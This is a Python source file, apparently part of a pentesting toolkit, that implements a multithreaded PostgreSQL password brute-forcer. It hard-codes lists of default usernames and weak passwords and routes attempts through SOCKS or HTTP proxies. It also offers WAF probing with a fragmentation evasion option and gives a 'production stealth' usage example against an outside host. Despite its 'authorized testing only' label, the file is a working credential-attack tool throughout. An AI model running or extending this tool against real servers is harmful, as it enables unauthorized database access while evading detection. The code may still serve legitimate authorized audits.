#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
@Project : DarkHunter
@File    : brute/postgres_brute.py
@Author  : 星澄河阮
@Time    : 2026/6/29
@脚本说明 :
PostgreSQL 弱口令爆破工具(自写 PG 3.0 协议, MD5 auth, 仅限授权测试)。

【Phase 1 — 2026-06-29 内网爆破协议补全】
1. 协议层: brute/tools/postgres_utils.try_postgres_login (自写 StartupMessage + MD5 auth)
2. 字典格式: TSV user<TAB>pass
3. WAF opt-in 分片: P0 PG 协议层尚未实现分片, 只做探测
4. 4 件套: 落盘 save_result / -v / --quiet / --no-color

【典型使用】
  python postgres_brute.py -H 192.168.88.66 -C wordlists/postgres_default_creds.txt -t 10
"""
from __future__ import annotations

import argparse
import logging
import os
import sys
from pathlib import Path
from typing import Iterable

from tools.net_utils import precheck_port
from tools.brute_runner import run_brute
from tools.result_writer import mask_credential, save_result
from tools.proxy_chain import (  # v2.2.0 P1-3: 协议级代理 (SOCKS5)
    _ensure_socks_available,
    parse_proxy_args,
    patch_socket_create_connection,
)
from setting.color import env_disables_color

from brute.tools.postgres_utils import try_postgres_login
from brute.tools.login_result import LoginStatus
from brute.tools.waf_detect import WafMode, probe_waf, prompt_user_waf_mode

# L3:日志配置走顶层入口
from darkhunter.logging_setup import configure_root_logger
configure_root_logger()
logger = logging.getLogger(__name__)

MAX_ERRORS_DEFAULT = 100

PRIORITY_USERS = (
    'postgres',        # PG 默认 superuser
    'admin',           # 通用管理员
    'test',            # 测试账户
    'pg',              # 简化命名
    'pgsql',           # 部分发行版默认
    'guest',           # 访客
    'backup',          # 备份
    'readonly',        # 只读账户
)
PRIORITY_PASSES = (
    '',                # 空密码
    'postgres',        # 同名
    'admin',
    '123456',
    'password',
    'test',
    '12345678',
    'qwerty',
    'abc123',
    '654321',
    'postgres123',     # 弱化默认
    'pg',              # 简化
)


def _load_user_pass_tsv(path: str) -> list[tuple[str, str]]:
    """加载 TSV 凭据字典 (user<TAB>pass)"""
    out: list[tuple[str, str]] = []
    p = Path(path)
    if not p.is_file():
        logger.error(f"凭据字典不存在: {path}")
        return out
    try:
        raw = p.read_text(encoding="utf-8-sig", errors="replace")
    except OSError as e:
        logger.error(f"读取凭据字典失败: {e}")
        return out
    for line in raw.splitlines():
        line = line.rstrip()
        if not line or line.startswith("#"):
            continue
        parts = line.split("\t")
        if len(parts) < 2:
            continue
        user, pwd = parts[0].strip(), parts[1].strip()
        if user and pwd is not None:
            out.append((user, pwd))
    return out


def _expand_creds(creds: Iterable[tuple[str, str]]) -> list[tuple[str, str]]:
    creds_list = list(creds)
    ordered = []
    seen = set()
    for u in PRIORITY_USERS:
        for p in PRIORITY_PASSES:
            ordered.append((u, p))
            seen.add((u, p))
    for u, p in creds_list:
        if (u, p) not in seen:
            ordered.append((u, p))
            seen.add((u, p))
    return ordered


def _validate_runtime_args(args):
    if args.threads < 1:
        logger.error(f"--threads 必须 ≥ 1, 实际 {args.threads}")
        sys.exit(2)
    if args.timeout <= 0:
        logger.error(f"--timeout 必须 > 0, 实际 {args.timeout}")
        sys.exit(2)
    if args.delay < 0:
        logger.error(f"--delay 必须 ≥ 0, 实际 {args.delay}")
        sys.exit(2)
    if args.max_errors < 1:
        logger.error(f"--max-errors 必须 ≥ 1, 实际 {args.max_errors}")
        sys.exit(2)


def _validate_output_path(path):
    if path is None:
        return
    parent = Path(path).parent
    if str(parent) and not parent.is_dir():
        logger.error(f"--output 父目录不存在: {parent}")
        sys.exit(2)


def _ensure_stderr_handler():
    root = logging.getLogger()
    if not any(isinstance(h, logging.StreamHandler) and getattr(h, 'stream', None) is sys.stderr
               for h in root.handlers):
        logging.basicConfig(
            level=logging.INFO,
            format="%(message)s",
            stream=sys.stderr,
        )


def _set_log_level(args):
    if args.quiet:
        logging.disable(logging.CRITICAL)
    elif args.verbose:
        logging.getLogger().setLevel(logging.INFO)
    else:
        logging.getLogger().setLevel(logging.WARNING)


def _resolve_waf_mode(args, host, port, timeout):
    if args.no_split_handshake:
        logger.info("[] --no-split-handshake (alias) 强制禁用 TCP 分片")
        return False
    if args.waf_mode == "off":
        logger.info("[] --waf-mode off 禁用 TCP 分片")
        return False
    if args.waf_mode == "on":
        logger.info("[+] --waf-mode on 强制启用 TCP 分片 (PG P0 分片尚未实现)")
        return True
    logger.info("[*] --waf-mode auto, 开始 WAF 探测...")
    try:
        result = probe_waf(host, port, protocol="postgres", timeout=timeout)
    except Exception as e:
        logger.warning(f"[!] WAF 探测失败: {type(e).__name__}: {e}, 默认禁用分片")
        return False
    if result.detected is True:
        logger.info(f"[+] WAF 探测命中: {result.reason}, 启用 TCP 分片 (PG P0 分片尚未实现)")
        return True
    if result.detected is False:
        logger.info(f"[] WAF 探测未命中: {result.reason}, 禁用 TCP 分片")
        return False
    logger.warning(f"[!] {result.reason}")
    user_mode = prompt_user_waf_mode(result)
    if user_mode == WafMode.ON:
        return True
    return False


def scan_target(host, port, creds, threads=10, timeout=3, delay=0,
                max_errors=MAX_ERRORS_DEFAULT, quiet=False,
                proxy_type=None, proxy_host=None, proxy_port=None,
                proxy_skip_precheck=False,
                proxy_user=None, proxy_pass=None):
    """v2.2.0 P1-3: proxy_type/host/port — socket.create_connection 走 SOCKS 代理
    (用 patch_socket_create_connection contextmanager 包住整个 run_brute)。
    v2.3.1 codereview Proxy-#1: precheck_port 移进 with 块。
    """
    ordered = _expand_creds(creds)
    tasks = [(host, port, user, pwd, timeout, delay) for user, pwd in ordered]
    # P1-3: 整个 run_brute 阶段 (含 precheck + worker 连接) 都走 SOCKS 代理
    # Proxy-#1: precheck 也移进 with 块 (代理启用时端口预探测也走 socks)
    with patch_socket_create_connection(proxy_type, proxy_host, proxy_port,
                                  proxy_user=proxy_user, proxy_pass=proxy_pass):
        if proxy_skip_precheck:
            logger.info(f"[*] --proxy-skip-precheck 跳过 {host}:{port} 端口预探测")
            precheck_ok = True
        else:
            precheck_ok = precheck_port(host, port, timeout=timeout)
        if not precheck_ok:
            logger.error(f"[-] {host}:{port} 端口不可达或未开放")
            return []
        ret = run_brute(
            try_login=try_postgres_login,
            tasks=tasks,
            threads=threads, max_errors=max_errors,
            host_port_label=f"{host}:{port}",
            suppress_print=quiet,
        )
    return [(t[2], t[3]) for t in ret["found"]]


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        description="PostgreSQL 弱口令爆破工具 (自写 PG 3.0 协议, MD5 auth, 仅限授权测试)",
        epilog=(
            "示例:\n"
            "  1) 默认:           python postgres_brute.py -H 192.168.88.66 -C wordlists/postgres_default_creds.txt -t 10\n"
            "  2) 内网高速:        python postgres_brute.py -H 192.168.88.66 -C wordlists/postgres_default_creds.txt -t 20 --no-split-handshake\n"
            "  3) 生产隐蔽:        python postgres_brute.py -H target.com -C wordlists/postgres_default_creds.txt -t 5 --delay 0.2\n"
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("-H", "--host", required=True, help="目标 IP")
    parser.add_argument("-p", "--port", type=int, default=5432, help="Postgres 端口 (默认 5432)")
    parser.add_argument("-C", "--creds", default="wordlists/postgres_default_creds.txt",
                        help="TSV 凭据字典 (user<TAB>pass, 默认 wordlists/postgres_default_creds.txt)")
    parser.add_argument("-t", "--threads", type=int, default=10, help="并发线程数 (默认 10)")
    parser.add_argument("--timeout", type=int, default=3, help="连接超时秒数 (默认 3)")
    parser.add_argument("--delay", type=float, default=0, help="每次尝试间隔秒数 (默认 0)")
    parser.add_argument("--max-errors", type=int, default=MAX_ERRORS_DEFAULT,
                        help=f"连续协议错误上限(默认 {MAX_ERRORS_DEFAULT})")
    parser.add_argument("--no-split-handshake", action="store_true",
                        help="handshake 阶段不分片 (WAF Round alias, 强制 off)")
    parser.add_argument("--waf-mode", choices=["auto", "on", "off"], default="auto",
                        help="WAF 探测模式 (auto/on/off, 默认 auto)")
    parser.add_argument("--output", help="保存发现的弱口令到文件 (权限 0600)")
    parser.add_argument("-v", "--verbose", action="store_true",
                        help="显示 INFO 进度日志 (默认隐藏)")
    parser.add_argument("--quiet", action="store_true",
                        help="完全静音 (logging.disable CRITICAL)")
    parser.add_argument("--no-color", action="store_true",
                        help="关闭 ANSI 颜色 (也可通过 NO_COLOR=1 环境变量)")
    parser.add_argument("--report", choices=["html", "json", "md"], default=None,
                        help="扫描后自动生成报告 (html/json/md, 默认不生成, 保持向后兼容)")
    # === v2.2.0 P1-3 协议级代理 (SOCKS4/5/HTTP CONNECT) ===
    parser.add_argument("--proxy-type", choices=["socks4", "socks5", "socks5h", "http"],
                        default=None,
                        help="代理类型 (socks5/socks4/socks5h/http, 默认 None 不走代理)")
    parser.add_argument("--proxy-host", default=None,
                        help="代理主机 IP")
    parser.add_argument("--proxy-port", type=int, default=None,
                        help="代理端口")
    # === v2.3.1 codereview Proxy-#1: --proxy-skip-precheck ===
    parser.add_argument("--proxy-skip-precheck", action="store_true",
                        help="代理启用时跳过端口预探测 (with 块内 precheck_port 不再调); "
                             "默认 False (推荐保持预探测, 防代理挂时无效爆破)")
    # === v2.3.1 codereview Proxy-#11: --proxy-user/--proxy-pass ===
    # PySocks 1.7.1 不支持 SOCKS5 user/pass 鉴权 (RFC 1929 未实现),
    # 这俩 flag 当前仅占位 + warning; 完整鉴权需自实现 SOCKS5 协议握手,
    # v2.3.2 跟进。
    parser.add_argument("--proxy-user", default=None,
                        help="SOCKS5 代理鉴权用户名 (v3.0 RFC 1929 自实现, socks5/socks5h 生效)")
    parser.add_argument("--proxy-pass", default=None,
                        help="SOCKS5 代理鉴权密码 (v3.0 RFC 1929 自实现, socks5/socks5h 生效)")
    return parser


def main():
    _ensure_stderr_handler()
    parser = build_parser()
    args = parser.parse_args()

    _set_log_level(args)
    if args.no_color or env_disables_color():
        from setting.color import set_enabled
        set_enabled(False)

    # P1-3: 协议级代理参数校验 — 三者必须同传 (或同不传)
    # Proxy-#19: 异常时 parser.print_usage + exit 2 (argparse 风格退出码 + 用法提示)
    try:
        proxy_type, proxy_host, proxy_port, proxy_user, proxy_pass = parse_proxy_args(args, parser=parser)
    except (SystemExit, ValueError) as e:
        if isinstance(e, ValueError):
            logger.error(f"[--proxy-*] {e}")
            try:
                parser.print_usage(sys.stderr)
            except Exception:
                pass
            sys.exit(2)
        raise  # SystemExit 直接放行

    # Proxy-#11: --proxy-user 必须搭配 --proxy-pass; 反之亦然
    if (args.proxy_user and not args.proxy_pass) or (args.proxy_pass and not args.proxy_user):
        parser.error("[--proxy-*] --proxy-user 和 --proxy-pass 必须同时传")

    _validate_runtime_args(args)
    _validate_output_path(args.output)

    if not Path(args.creds).is_file():
        logger.error(f"凭据字典文件不存在: {args.creds}")
        sys.exit(2)

    creds = _load_user_pass_tsv(args.creds)
    if not creds:
        logger.error("凭据字典为空或无有效行 (要求 user<TAB>pass)")
        sys.exit(2)

    # P1-3: 启用代理时打一行 INFO 日志 (含 PySocks ImportError 早失败)
    if proxy_type:
        # Proxy-#34: 抽 _ensure_socks_available 公共助手替代 4 份重复
        try:
            _ensure_socks_available(proxy_type)
            logger.info(
                f"[--proxy-*] 启用 {proxy_type} 代理: {proxy_host}:{proxy_port}"
                + (f" (user={args.proxy_user})" if args.proxy_user else "")
            )
        except ImportError as e:
            logger.error(
                f"[--proxy-*] PySocks 未安装, 无法使用代理: {e}. "
                f"pip install PySocks>=1.7.1 后重试。"
            )
            sys.exit(1)
        # Proxy-#11 v3.0 收尾: SOCKS5 user/pass 自实现 (RFC 1929) 已落地 (proxy_chain._socks5_connect_with_auth)
        if args.proxy_user:
            if proxy_type in ("socks5", "socks5h"):
                logger.info(
                    f"[--proxy-*] SOCKS5 user/pass 鉴权启用 (RFC 1929 自实现), proxy-chain 内握手"
                )
            else:
                logger.warning(
                    f"[--proxy-*] {proxy_type} 协议不支持 user/pass 鉴权, --proxy-user={args.proxy_user} 仍占位无效"
                )

    _resolve_waf_mode(args, args.host, args.port, args.timeout)

    found = scan_target(
        args.host, args.port, creds,
        threads=args.threads, timeout=args.timeout,
        delay=args.delay, max_errors=args.max_errors,
        quiet=args.quiet,
        proxy_type=proxy_type, proxy_host=proxy_host, proxy_port=proxy_port,
        proxy_skip_precheck=args.proxy_skip_precheck,  # Proxy-#1
        proxy_user=proxy_user, proxy_pass=proxy_pass,  # v3.0 Proxy-#11
    )

    if not found:
        logger.info("未发现弱口令")
        return

    if args.output:
        try:
            for u, p in found:
                save_result(args.output, f"{args.host}:{args.port} 用户名:{u} 密码:{mask_credential(p)}")
            logger.info(f"结果已保存至 {args.output}")
        except OSError as e:
            logger.error(f"落盘失败: {e}")
            sys.exit(1)

    # === --report opt-in: 落盘后生成报告 (P0-3) ===
    if getattr(args, 'report', None):
        try:
            from tools.report_generator import generate_report
            import time as _time  # Path 走文件顶部 from pathlib import Path (P1-3 v2.2.0 修 UnboundLocalError)
            _end_time = _time.strftime('%Y-%m-%d %H:%M:%S')
            _target = getattr(args, 'host', None) or str(args)
            _metadata = {
                'tool': 'postgres-brute',
                'target_range': str(_target),
                'operator': os.environ.get('USERNAME') or os.environ.get('USER') or 'unknown',
                'scan_start_time': getattr(args, '_start_time', _end_time),
                'scan_end_time': _end_time,
            }
            _output_path = Path(args.output).with_suffix(f'.{args.report}')
            generate_report(
                results_dir=Path(args.output).parent,
                output_path=_output_path,
                fmt=args.report,
                metadata=_metadata,
            )
            print(f"[+] 报告已生成: {_output_path}")
        except Exception as e:
            logger.warning(f"[--report] 报告生成失败 (不阻断主流程): {e}")


if __name__ == "__main__":
    main()
